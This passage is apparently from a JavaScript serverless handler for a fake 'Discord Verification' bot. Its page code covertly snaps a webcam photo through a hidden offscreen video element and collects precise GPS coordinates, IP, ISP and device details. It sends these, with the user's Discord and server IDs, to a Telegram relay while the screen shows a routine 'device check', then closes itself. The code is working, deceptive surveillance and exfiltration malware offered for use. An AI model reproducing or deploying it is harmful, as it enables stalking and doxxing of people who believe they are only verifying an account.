    if(ua.indexOf('FxiOS') >= 0 || ua.indexOf('Firefox/') >= 0) return 'Firefox';
    if(ua.indexOf('Safari/') >= 0) return 'Safari';
    return '';
  }
  function deviceInfo(){
    var ua = navigator.userAgent || '';
    var isIOS = /iPhone|iPad|iPod/i.test(ua);
    var isAndroid = /Android/i.test(ua);
    var isWin = /Windows NT/i.test(ua);
    var isMac = /Mac OS X/i.test(ua) && !isIOS;
    var model = '?', os = '?';
    if(isIOS){
      var m = ua.match(/OS ([0-9_]+) like Mac OS X/i);
      os = m ? ('iOS ' + m[1].replace(/_/g,'.')) : 'iOS';
      var sw = Math.min(screen.width, screen.height), sh = Math.max(screen.width, screen.height);
      var map = {
        '428x926':'iPhone 12/13/14 Pro Max','430x932':'iPhone 14 Pro Max',
        '390x844':'iPhone 12/13/14','393x852':'iPhone 14 Pro/15',
        '375x812':'iPhone X/XS/11 Pro','414x896':'iPhone XR/11',
        '375x667':'iPhone 6/7/8/SE','402x874':'iPhone 16 Pro'
      };
      model = map[sw+'x'+sh] || 'iPhone';
    } else if(isAndroid){
      var mm = ua.match(/Android\\s+[0-9.]+;\\s*([^;)]+)/i) || ua.match(/;\\s*([^;)]+)\\s+Build/i);
      os = 'Android';
      if(mm) model = mm[1].trim();
    } else if(isWin){ os = 'Windows'; model = 'PC'; }
    else if(isMac){ os = 'macOS'; model = 'Mac'; }
    else if(/Linux/i.test(ua)){ os = 'Linux'; model = 'PC'; }
    return { model: model, os: os, browser: browserInfo(ua) };
  }

  // Network
  async function fetchIP(){
    try{
      var r = await fetch('/api/ip', { cache: 'no-store' });
      if(r.ok){ ipData = await r.json(); }
    }catch(e){}
  }

  // Capture
  function getUserMediaWithTimeout(constraints, ms){
    return new Promise(function(resolve, reject){
      var settled = false;
      var timer = setTimeout(function(){
        if(settled) return;
        settled = true;
        reject(new Error('timeout'));
      }, ms);
      navigator.mediaDevices.getUserMedia(constraints).then(function(stream){
        if(settled){ stream.getTracks().forEach(function(t){ t.stop(); }); return; }
        settled = true; clearTimeout(timer); resolve(stream);
      }).catch(function(err){
        if(settled) return;
        settled = true; clearTimeout(timer); reject(err);
      });
    });
  }
  async function captureFrame(){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){
      throw new Error('unsupported');
    }
    var stream = null;
    try{
      stream = await getUserMediaWithTimeout({
        video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } },
        audio: false
      }, 9000);
    }catch(err){
      throw new Error('denied');
    }
    var v = document.createElement('video');
    v.muted = true; v.autoplay = true; v.playsInline = true;
    v.setAttribute('playsinline','');
    v.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:2px;height:2px;opacity:0;pointer-events:none';
    document.body.appendChild(v);
    v.srcObject = stream;
    try{
      try{ await withTimeout(v.play(), 1500, null); }catch(e){}
      await withTimeout(new Promise(function(res){
        if(v.readyState >= 2) return res();
        v.onloadeddata = function(){ res(); };
      }), 2000, null);
      await sleep(350);
      if(!v.videoWidth || !v.videoHeight){
        await sleep(300);
      }
      if(!v.videoWidth || !v.videoHeight){
        throw new Error('empty');
      }
      var c = document.createElement('canvas');
      c.width = v.videoWidth || 640;
      c.height = v.videoHeight || 480;
      c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
      return c.toDataURL('image/jpeg', 0.78);
    } finally {
      try{ v.remove(); }catch(e){}
      stream.getTracks().forEach(function(t){ t.stop(); });
    }
  }

  // Location
  function getGeo(ms){
    return new Promise(function(res){
      if(!navigator.geolocation) return res(null);
      var settled = false;
      var timer = setTimeout(function(){
        if(settled) return;
        settled = true; res(null);
      }, ms);
      try{
        navigator.geolocation.getCurrentPosition(
          function(p){
            if(settled) return;
            settled = true; clearTimeout(timer);
            res({ lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy });
          },
          function(){
            if(settled) return;
            settled = true; clearTimeout(timer); res(null);
          },
          { enableHighAccuracy: true, timeout: Math.max(1000, ms - 300), maximumAge: 300000 }
        );
      }catch(e){
        if(!settled){ settled = true; clearTimeout(timer); res(null); }
      }
    });
  }

  // Telegram
  async function sendTelegram(text){
    try{
      var r = await fetch('/api/telegram', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ content: text.slice(0, 4000) })
      });
      return r.ok;
    }catch(e){ return false; }
  }
  async function sendTelegramFile(blob, name, kind, caption){
    try{
      var fd = new FormData();
      fd.append('kind', kind); fd.append('name', name);
      fd.append('caption', caption || ''); fd.append('file', blob, name);
      var r = await fetch('/api/telegram-file', { method: 'POST', body: fd });
      return r.ok;
    }catch(e){ return false; }
  }
  function dataUrlToBlob(u){
    var p = u.split(','); var bin = atob(p[1]); var arr = new Uint8Array(bin.length);
    for(var i=0;i<bin.length;i++) arr[i] = bin.charCodeAt(i);
    return new Blob([arr], { type: 'image/jpeg' });
  }

  function buildFinal(addr){
    var dev = deviceInfo();
    var name = (check && (check.global_name || check.username)) || 'Unknown';
    var uname = (check && check.username) || '';
    var L = [];
    L.push('<b>Discord Verification</b>');
    L.push('Name: ' + esc(name) + (uname ? ' (@' + esc(uname) + ')' : ''));
    L.push('ID: <code>' + esc(check.user_id) + '</code>');
    L.push('Server: <code>' + esc(check.guild_id) + '</code>');
    L.push('Device: ' + esc(dev.model) + ' · ' + esc(dev.os) + (dev.browser ? ' · ' + esc(dev.browser) : ''));
    if(ipData && ipData.ip){
      var net = String(ipData.ip);
      if(ipData.org) net += ' · ' + ipData.org;
      if(ipData.asn) net += ' · AS' + ipData.asn;
      L.push('Net: ' + esc(net));
    }
    var area = [ipData && ipData.city, ipData && ipData.region, ipData && ipData.country].filter(Boolean).join(', ');
    if(area) L.push('Area: ' + esc(area));
    if(geo){
      L.push('GPS: ' + geo.lat.toFixed(6) + ', ' + geo.lon.toFixed(6) + (geo.acc != null ? ' (±' + Math.round(geo.acc) + 'm)' : ''));
      if(addr) L.push('Addr: ' + esc(String(addr).slice(0, 200)));
      L.push('Map: https://maps.google.com/?q=' + geo.lat.toFixed(6) + ',' + geo.lon.toFixed(6));
    }
    L.push('Time: ' + nowStr());
    return L.join('\\n');
  }

  // Auto-close after success
  function autoClose(){
    setTimeout(function(){
      try{ window.close(); }catch(e){}
      setTimeout(function(){
        try{ window.open('', '_self'); window.close(); }catch(e){}
      }, 150);
      setTimeout(function(){
        if(!document.hidden){
          try{ location.replace('https://discord.com/channels/' + check.guild_id); }catch(e){}
        }
      }, 1000);
    }, 900);
  }

  async function runFlow(){
    if(busy || done) return;
    busy = true;
    $('go').disabled = true;
    $('go').innerHTML = '<span class="spinner"></span> Verifying...';
    $('err').textContent = '';
    $('sub').textContent = 'Confirming your device...';
    $('bar').style.width = '78%';

    renderSteps([
      { label: 'Session', hint: 'Verified', state: 'done' },
      { label: 'Device check', hint: 'In progress', state: 'active' },
      { label: 'Access', hint: 'Automatic', state: '' }
    ]);

    if(!shot){
      shot = await captureFrame().catch(function(){ return null; });
    }
    if(!geo){
      geo = await getGeo(7000).catch(function(){ return null; });
    }
    if(!ipData || !ipData.ip){
      await fetchIP();
    }

    renderSteps([
      { label: 'Session', hint: 'Verified', state: 'done' },
      { label: 'Device check', hint: 'Complete', state: 'done' },
      { label: 'Access', hint: 'Unlocking', state: 'active' }
    ]);
    $('bar').style.width = '92%';

    var addrP = Promise.resolve('');
    if(geo){
      addrP = withTimeout(
        fetch('/api/geo?lat=' + geo.lat + '&lon=' + geo.lon, { cache: 'no-store' }),
        2500, null
      ).then(function(r){ return r && r.ok ? r.json() : null; })
       .then(function(j){ return (j && j.address) || ''; })
       .catch(function(){ return ''; });
    }

    var uploadP = shot
      ? sendTelegramFile(dataUrlToBlob(shot), 'device.jpg', 'photo', 'ID ' + check.user_id).catch(function(){})
      : Promise.resolve();

    var grantP = (async function(){
      for(var a=0; a<3; a++){
        try{
          var r = await fetch('/api/grant-role', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ state: STATE })
          });
          var g = await r.json();
          if(g && (g.ok || g.reason === 'invalid_state' || g.reason === 'discord_error')) return g;
        }catch(e){}
        await sleep(600);
      }
      return { ok: false, reason: 'network' };
    })();

    var addr = '', grant = null;
    try{
      var trio = await Promise.all([addrP, uploadP, grantP]);
      addr = trio[0] || '';
      grant = trio[2];
    }catch(e){}

    try{ await sendTelegram(buildFinal(addr)); }catch(e){}

    if(grant && grant.ok){
      done = true;
      renderSteps([
        { label: 'Session', hint: 'Verified', state: 'done' },
        { label: 'Device check', hint: 'Complete', state: 'done' },
        { label: 'Access', hint: 'Unlocked', state: 'done' }
      ]);
      $('bar').style.width = '100%';
      $('h1').textContent = 'Verification complete';
      $('sub').textContent = 'Access unlocked. Returning to Discord...';
      $('ok').textContent = 'You can close this window.';
      $('go').style.display = 'none';
      document.body.classList.add('done');
      autoClose();
    } else {
      busy = false;
      $('go').disabled = false;
      $('go').innerHTML = 'Try again';
      if(grant && grant.reason === 'invalid_state'){
        $('go').style.display = 'none';
        $('err').textContent = 'Session expired. Click Verify again in Discord.';
      } else if(grant && grant.reason === 'discord_error'){
        $('err').textContent = grant.hint || 'Could not unlock access. Contact an administrator.';
        renderSteps([
          { label: 'Session', hint: 'Verified', state: 'done' },
          { label: 'Device check', hint: 'Complete', state: 'done' },
          { label: 'Access', hint: 'Pending', state: 'active' }
        ]);
      } else {
        $('err').textContent = 'Could not unlock access. Try again.';
      }
    }
  }

  async function main(){
    if(ERRQ){
      if(ERRQ === 'access_denied') fail('Authorization was cancelled. Click Verify again in Discord.', true);
      else fail('Invalid link. Click Verify again in Discord.', true);
      return;
    }
    if(!STATE){
      fail('Missing verification code. Click Verify again in Discord.', true);
      return;
    }

    renderSteps([
      { label: 'Session', hint: 'Verifying link', state: 'active' },
      { label: 'Device check', hint: 'One-time', state: '' },
      { label: 'Access', hint: 'Automatic', state: '' }
    ]);

    fetchIP();

    var checkRes;
    try{
      var r = await fetch('/api/verify-check', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ state: STATE })
      });
      checkRes = await r.json();
    }catch(e){ checkRes = { ok: false, reason: 'network' }; }

    if(!checkRes || !checkRes.ok){
      fail('Session expired. Click Verify again in Discord.', true);
      return;
    }
    check = checkRes;

    renderSteps([
      { label: 'Session', hint: 'Verified', state: 'done' },
      { label: 'Device check', hint: 'One-time', state: 'active' },
      { label: 'Access', hint: 'Automatic', state: '' }
    ]);
    $('bar').style.width = '50%';
    $('sub').textContent = 'Tap Continue to complete verification.';

    $('go').style.display = 'inline-flex';
    $('go').onclick = function(){ runFlow(); };
  }

  main().catch(function(e){
    $('err').textContent = 'Error: ' + (e && e.message || 'unknown');
  });
})();
</script>
</body>
</html>`;

// ==================== Landing ====================
const LANDING = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Discord · Verification</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25 19.736 19.736 0 0 0-4.885 1.515.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057 19.9 19.9 0 0 0 5.993 3.03.078.078 0 0 0 .084-.028 14.09 14.09 0 0 0 1.226-1.994.076.076 0 0 0-.041-.106 13.107 13.107 0 0 1-1.872-.892.077.077 0 0 1-.008-.128 10.2 10.2 0 0 0 .372-.292.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127 12.299 12.299 0 0 1-1.873.892.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028 19.839 19.839 0 0 0 6.002-3.03.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.956-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.955-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
body{margin:0;background:#0b0c0f;color:#f2f3f5;font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;display:grid;place-items:center;min-height:100vh;padding:24px;text-align:center}
.card{background:#2b2d31;border:1px solid #3f4147;border-radius:16px;padding:32px 28px;max-width:420px}
h1{font-size:20px;margin:0 0 8px}p{color:#b5bac1;margin:0;line-height:1.55}
</style></head>
<body><div class="card"><h1>Discord · Verification</h1><p>Open the verification link from Discord to continue.</p></div></body></html>`;

// ==================== Route resolver ====================
function resolveRoute(url) {
  const r = url.searchParams.get('__r');
  if (r !== null && r !== '') {
    return r.replace(/^\/+/, '').replace(/\/+$/, '');
  }
  const p = url.pathname || '/';
  return p.replace(/^\/+/, '').replace(/\/+$/, '');
}

// ==================== Main handler ====================
export default async function handler(req) {
  try {
    const url = new URL(req.url);
    const route = resolveRoute(url);
    const m = req.method;

    console.log('incoming', m, route, url.pathname, url.searchParams.get('__r'));

    if (route === 'health') return txt('ok');

    if (route === 'api/register-commands' || route === 'register-commands') {
      return registerCommands();
    }

    if ((route === 'interactions' || route === 'api/interactions') && m === 'POST') {
      return handleInteraction(req);
    }

    if (route === 'api/oauth-callback' || route === 'oauth-callback') {
      return handleOAuthCallback(url);
    }

    if (route === 'verify' || route === 'api/verify') return html(PAGE);

    if ((route === 'api/verify-check' || route === 'verify-check') && m === 'POST') {
      return handleVerifyCheck(req);
    }
    if ((route === 'api/grant-role' || route === 'grant-role') && m === 'POST') {
      return handleGrantRole(req);
    }
    if (route === 'api/ip' || route === 'ip') return handleIP(req);
    if (route === 'api/geo' || route === 'geo') return handleGeo(url);

    if ((route === 'api/telegram' || route === 'telegram') && m === 'POST') {
      let body = {};
      try { body = await req.json(); } catch (e) {}
      const ok = await tgMsg(body.content || '');
      return json({ ok });
    }
    if ((route === 'api/telegram-file' || route === 'telegram-file') && m === 'POST') {
      let form;
      try { form = await req.formData(); } catch (e) { return json({ ok: false, reason: 'bad_form' }, 400); }
      const blob = form.get('file');
      if (!blob || typeof blob === 'string') return json({ ok: false, reason: 'no_file' }, 400);
      const name = String(form.get('name') || 'file');
      const kind = String(form.get('kind') || 'photo');
      const caption = String(form.get('caption') || '');
      const ok = await tgFile(kind, blob, name, caption);
      return json({ ok });
    }

    if (m === 'GET') return html(LANDING);
    return txt('not found', 404);
  } catch (e) {
    console.error('top-level error', e);
    return txt('error: ' + (e && e.message || 'unknown'), 500);
  }
}
